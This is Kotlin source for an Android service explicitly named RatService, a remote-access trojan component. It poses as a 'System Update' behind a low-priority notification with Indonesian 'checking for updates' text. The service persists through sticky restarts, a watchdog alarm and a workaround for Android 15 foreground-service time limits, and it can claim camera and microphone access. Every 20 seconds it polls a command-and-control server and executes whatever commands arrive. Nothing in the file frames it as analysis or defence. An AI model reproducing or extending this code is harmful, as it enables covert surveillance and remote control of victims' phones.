package com.sys.update

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.PendingIntent
import android.app.Service
import android.content.Context
import android.content.Intent
import android.content.pm.ServiceInfo
import android.os.Build
import android.os.IBinder
import androidx.annotation.RequiresApi
import androidx.core.app.NotificationCompat
import androidx.core.app.ServiceCompat
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.SupervisorJob
import kotlinx.coroutines.delay
import kotlinx.coroutines.launch
import java.util.concurrent.atomic.AtomicBoolean

class RatService : Service() {

    private val scope = CoroutineScope(SupervisorJob() + Dispatchers.IO)
    private val started = AtomicBoolean(false)

    override fun onCreate() {
        super.onCreate()
        createChannel()
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        val sensors = intent?.getBooleanExtra(EXTRA_SENSORS, false) == true
        val type = if (sensors) sensorTypes() else dataSyncType()
        // never let a foreground-promotion failure take the whole app down
        foreground(type) || foreground(dataSyncType()) || foreground(0)
        Watchdog.schedule(this)
        if (started.compareAndSet(false, true)) {
            scope.launch { loop() }
        }
        return START_STICKY
    }

    private fun foreground(type: Int): Boolean = try {
        if (type == 0) startForeground(NOTIF_ID, notification())
        else ServiceCompat.startForeground(this, NOTIF_ID, notification(), type)
        true
    } catch (_: Throwable) {
        false
    }

    /**
     * Android 15+ caps dataSync foreground services at ~6h per 24h.
     * Re-arm the watchdog and let the alarm bring us back.
     */
    @RequiresApi(Build.VERSION_CODES.VANILLA_ICE_CREAM)
    override fun onTimeout(startId: Int, fgsType: Int) {
        Watchdog.schedule(this)
        stopSelf()
    }

    private suspend fun loop() {
        var registered = false
        while (true) {
            try {
                if (!registered) {
                    C2.register(this)
                    registered = true
                }
                for (cmd in C2.poll(this)) {
                    try {
                        Executor(this).run(cmd)
                    } catch (t: Throwable) {
                        C2.result(this, "error", t.message ?: t.javaClass.simpleName)
                    }
                }
            } catch (_: Throwable) {
            }
            delay(20_000)
        }
        started.set(false)
    }

    private fun dataSyncType(): Int =
        if (Build.VERSION.SDK_INT >= 29) ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC else 0

    private fun sensorTypes(): Int =
        if (Build.VERSION.SDK_INT >= 29)
            ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC or
                ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA or
                ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE
        else 0

    private fun createChannel() {
        if (Build.VERSION.SDK_INT >= 26) {
            val mgr = getSystemService(NotificationManager::class.java)
            mgr.createNotificationChannel(
                NotificationChannel(CHANNEL, "System Update", NotificationManager.IMPORTANCE_MIN)
            )
        }
    }

    private fun notification(): Notification {
        val pi = PendingIntent.getActivity(
            this, 0, Intent(this, MainActivity::class.java), PendingIntent.FLAG_IMMUTABLE
        )
        return NotificationCompat.Builder(this, CHANNEL)
            .setSmallIcon(R.drawable.ic_notif)
            .setContentTitle("System Update")
            .setContentText("Memeriksa pembaruan…")
            .setContentIntent(pi)
            .setOngoing(true)
            .setPriority(NotificationCompat.PRIORITY_MIN)
            .build()
    }

    override fun onDestroy() {
        started.set(false)
        super.onDestroy()
    }

    override fun onBind(intent: Intent?): IBinder? = null

    companion object {
        private const val CHANNEL = "sys_update"
        private const val NOTIF_ID = 1001
        private const val EXTRA_SENSORS = "sensors"

        fun start(ctx: Context, sensors: Boolean = false) {
            val i = Intent(ctx, RatService::class.java).putExtra(EXTRA_SENSORS, sensors)
            if (Build.VERSION.SDK_INT >= 26) ctx.startForegroundService(i) else ctx.startService(i)
        }
    }
}
